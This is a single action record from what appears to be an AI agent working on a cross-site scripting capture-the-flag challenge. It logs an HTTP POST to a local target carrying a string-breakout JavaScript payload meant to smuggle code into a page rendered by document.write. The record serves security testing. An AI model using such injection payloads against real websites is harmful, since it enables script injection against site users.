# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 构造纯符号JS表达式使name求值结果包含XSS字符串并验证document.write输出

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证纯符号JS表达式是否使name求值为含XSS的字符串并通过document.write输出或返回flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"Sorry","method":"POST","post-params":"name=\"+{}[\"constructor\"]+\"","redirect-times":3,"regexp-match":"(?i)(flag|function|XSS)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"构造纯符号JS表达式使name求值结果包含XSS字符串并验证document.write输出","identifier":"js_expr_xss_output_test","next_movements":[{"id":"js_expr_with_xss_output","op":"doing"}]}
```

